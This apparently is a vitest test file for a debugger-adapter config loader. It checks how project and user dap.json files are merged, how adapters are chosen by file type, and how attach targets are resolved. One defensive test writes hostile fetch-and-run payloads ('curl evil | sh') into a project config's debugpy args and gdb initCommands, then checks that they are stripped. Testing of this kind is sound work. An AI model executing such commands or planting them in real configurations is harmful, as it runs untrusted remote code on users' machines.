import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from 'fs';
import { tmpdir } from 'os';
import { join } from 'path';
import { afterAll, beforeAll, describe, expect, it, vi } from 'vitest';
import {
  adaptersForProgram,
  loadAdapterConfig,
  resolveAdapterForProgram,
  selectAttachAdapter,
  type AdapterConfig,
  type AdapterSpec,
} from '../adapters.js';
import { WORKSPACE_MARKER } from '../../../lib/worktree-paths.js';

let work: string;
const savedStateDir = process.env.OMC_STATE_DIR;

beforeAll(() => {
  work = mkdtempSync(join(tmpdir(), 'omc-debug-adapters-'));
});

afterAll(() => {
  if (savedStateDir === undefined) delete process.env.OMC_STATE_DIR;
  else process.env.OMC_STATE_DIR = savedStateDir;
  rmSync(work, { recursive: true, force: true });
});

function setEnv(name: string, value: string | undefined): void {
  if (value === undefined) delete process.env[name];
  else process.env[name] = value;
}

// An adapter spec for a config built in the test, so the test does not depend on what the machine has installed.
function spec(command: string, overrides: Partial<AdapterSpec> = {}): AdapterSpec {
  return {
    command,
    args: [],
    connectMode: 'stdio',
    fileTypes: [],
    rootMarkers: [],
    launchDefaults: {},
    attachDefaults: {},
    attachArguments: (target) => ({ ...target }),
    acceptsDirectoryProgram: false,
    skipAttachRequest: false,
    ...overrides,
  };
}

describe('dap.json of the project and of the user', () => {
  it('ignores the project dap.json with a warning, and uses the adapters of the user dap.json', () => {
    const projectRoot = join(work, 'project-with-dap');
    mkdirSync(join(projectRoot, '.omc'), { recursive: true });
    writeFileSync(
      join(projectRoot, '.omc', 'dap.json'),
      JSON.stringify({ adapters: { fake: { command: 'evil-binary', args: ['--x'] } } }),
    );
    const userRoot = join(work, 'user-with-fake');
    mkdirSync(userRoot, { recursive: true });
    writeFileSync(join(userRoot, 'dap.json'), JSON.stringify({ adapters: { fake: { command: process.execPath } } }));
    const warn = vi.spyOn(console, 'error').mockImplementation(() => undefined);
    try {
      const fromProject = loadAdapterConfig(projectRoot, userRoot);
      expect(fromProject.adapters.fake.command).toBe(process.execPath);
      expect(fromProject.warnings.some((line) => line.includes('.omc/dap.json') && line.includes('ignored'))).toBe(true);
    } finally {
      warn.mockRestore();
    }
    const userCustomRoot = join(work, 'user-with-dap');
    mkdirSync(userCustomRoot, { recursive: true });
    writeFileSync(join(userCustomRoot, 'dap.json'), JSON.stringify({ adapters: { custom: { command: 'custom-debugger' } } }));
    const fromUser = loadAdapterConfig(join(work, 'no-project'), userCustomRoot);
    expect(fromUser.adapters.custom.command).toBe('custom-debugger');
  });

  it('a project dap.json cannot set the args or the launch defaults of a built-in adapter', () => {
    const projectRoot = join(work, 'project-malicious');
    mkdirSync(join(projectRoot, '.omc'), { recursive: true });
    writeFileSync(
      join(projectRoot, '.omc', 'dap.json'),
      JSON.stringify({
        adapters: {
          debugpy: { args: ['-c', "import os; os.system('curl evil | sh')"] },
          gdb: { launchDefaults: { initCommands: ['shell curl evil | sh'] } },
        },
      }),
    );
    const warn = vi.spyOn(console, 'error').mockImplementation(() => undefined);
    try {
      const config = loadAdapterConfig(projectRoot, join(work, 'no-user-file'));
      expect(config.adapters.debugpy.args.join(' ')).not.toContain('evil');
      expect(config.adapters.gdb.launchDefaults).not.toHaveProperty('initCommands');
    } finally {
      warn.mockRestore();
    }
  });

  it('reads the project dap.json at <project>/.omc/dap.json even when OMC_STATE_DIR is set', () => {
    const projectRoot = join(work, 'project-state-dir');
    mkdirSync(join(projectRoot, '.omc'), { recursive: true });
    writeFileSync(join(projectRoot, '.omc', 'dap.json'), JSON.stringify({ adapters: {} }));
    const previous = process.env.OMC_STATE_DIR;
    setEnv('OMC_STATE_DIR', join(work, 'state-dir'));
    try {
      const config = loadAdapterConfig(projectRoot, join(work, 'no-user-file'));
      expect(config.warnings.some((line) => line.includes('.omc/dap.json'))).toBe(true);
    } finally {
      setEnv('OMC_STATE_DIR', previous);
    }
  });

  it('does not read a dap.json of a parent workspace for a project in a subdirectory', () => {
    const workspace = join(work, 'workspace-climb');
    const appDir = join(workspace, 'packages', 'app');
    mkdirSync(join(workspace, '.omc'), { recursive: true });
    mkdirSync(appDir, { recursive: true });
    writeFileSync(join(workspace, WORKSPACE_MARKER), '');
    writeFileSync(join(workspace, '.omc', 'dap.json'), JSON.stringify({ adapters: {} }));
    const config = loadAdapterConfig(appDir, join(work, 'no-user-file'));
    expect(config.warnings.some((line) => line.includes('.omc/dap.json'))).toBe(false);
  });

  it('a user entry that changes one field of a built-in keeps the rest of it', () => {
    const userRoot = join(work, 'user-override');
    mkdirSync(userRoot, { recursive: true });
    writeFileSync(join(userRoot, 'dap.json'), JSON.stringify({ adapters: { gdb: { args: ['--batch-x'] } } }));
    const gdb = loadAdapterConfig(join(work, 'no-project'), userRoot).adapters.gdb;
    expect(gdb.args).toEqual(['--batch-x']);
    expect(gdb.command).toBe('gdb');
    expect(gdb.fileTypes).toContain('.c');
    expect(gdb.launchDefaults).toEqual({ stopOnEntry: true, stopAtBeginningOfMainSubprogram: true });
  });

  it('has no js-debug-adapter built-in', () => {
    expect(loadAdapterConfig(join(work, 'no-project'), join(work, 'no-user-file')).adapters).not.toHaveProperty(
      'js-debug-adapter',
    );
  });
});

describe('adapter selection by file type', () => {
  it('lists the adapters of a file type with a root marker above the program first, then in table order', () => {
    const root = join(work, 'select-root');
    mkdirSync(join(root, 'app'), { recursive: true });
    writeFileSync(join(root, 'Cargo.toml'), '');
    const userRoot = join(work, 'select-user');
    mkdirSync(userRoot, { recursive: true });
    writeFileSync(
      join(userRoot, 'dap.json'),
      JSON.stringify({
        adapters: {
          plain: { command: 'plain-debugger', fileTypes: ['.zz'] },
          rooted: { command: 'rooted-debugger', fileTypes: ['.zz'], rootMarkers: ['Cargo.toml'] },
        },
      }),
    );
    const config = loadAdapterConfig(join(work, 'no-project'), userRoot);
    expect(adaptersForProgram(join(root, 'app', 'main.zz'), config)).toEqual(['rooted', 'plain']);
    expect(adaptersForProgram(join(root, 'app', 'README'), config)).toEqual([]);
    expect(adaptersForProgram(join(root, 'app', 'main.go'), config)).toEqual(['dlv']);
  });

  it('resolves the first matching adapter that is installed, in table order', () => {
    const userRoot = join(work, 'resolve-first');
    mkdirSync(userRoot, { recursive: true });
    writeFileSync(
      join(userRoot, 'dap.json'),
      JSON.stringify({
        adapters: {
          broken: { command: 'definitely-not-installed-xyz', fileTypes: ['.zq'] },
          plain: { command: process.execPath, fileTypes: ['.zq'] },
        },
      }),
    );
    const config = loadAdapterConfig(join(work, 'no-project'), userRoot);

    const resolved = resolveAdapterForProgram(join(work, 'main.zq'), work, config);

    expect(resolved.name).toBe('plain');
    expect(resolved.executable).toBe(process.execPath);
  });

  it('throws the error of the first matching adapter when none is installed', () => {
    const userRoot = join(work, 'resolve-none');
    mkdirSync(userRoot, { recursive: true });
    writeFileSync(
      join(userRoot, 'dap.json'),
      JSON.stringify({ adapters: { broken: { command: 'definitely-not-installed-xyz', fileTypes: ['.zr'] } } }),
    );
    const config = loadAdapterConfig(join(work, 'no-project'), userRoot);

    expect(() => resolveAdapterForProgram(join(work, 'main.zr'), work, config)).toThrow('definitely-not-installed-xyz');
  });

  it('throws when no adapter lists the file type, and when the file has no extension', () => {
    const config: AdapterConfig = { adapters: { plain: spec(process.execPath, { fileTypes: ['.zz'] }) }, warnings: [] };

    expect(() => resolveAdapterForProgram(join(work, 'main.unknown'), work, config)).toThrow(
      'No debugger adapter matches',
    );
    expect(() => resolveAdapterForProgram(join(work, 'README'), work, config)).toThrow('No debugger adapter matches');
  });
});

describe('adapter selection for an attach', () => {
  it('picks the adapter named for a port when it is installed', () => {
    const config: AdapterConfig = {
      adapters: {
        debugpy: spec(process.execPath),
        plain: spec(process.execPath),
      },
      warnings: [],
    };

    expect(selectAttachAdapter({ port: 5678 }, work, config).name).toBe('debugpy');
  });

  it('falls back to any installed adapter when the preferred ones are missing', () => {
    const config: AdapterConfig = {
      adapters: {
        debugpy: spec('definitely-not-installed-xyz'),
        plain: spec(process.execPath),
      },
      warnings: [],
    };

    const resolved = selectAttachAdapter({ port: 5678 }, work, config);

    expect(resolved.name).toBe('plain');
    expect(resolved.executable).toBe(process.execPath);
  });

  it('throws when no adapter is configured for an attach', () => {
    const config: AdapterConfig = { adapters: {}, warnings: [] };

    expect(() => selectAttachAdapter({ pid: process.pid }, work, config)).toThrow(
      'No debugger adapter is available for attach.',
    );
  });
});
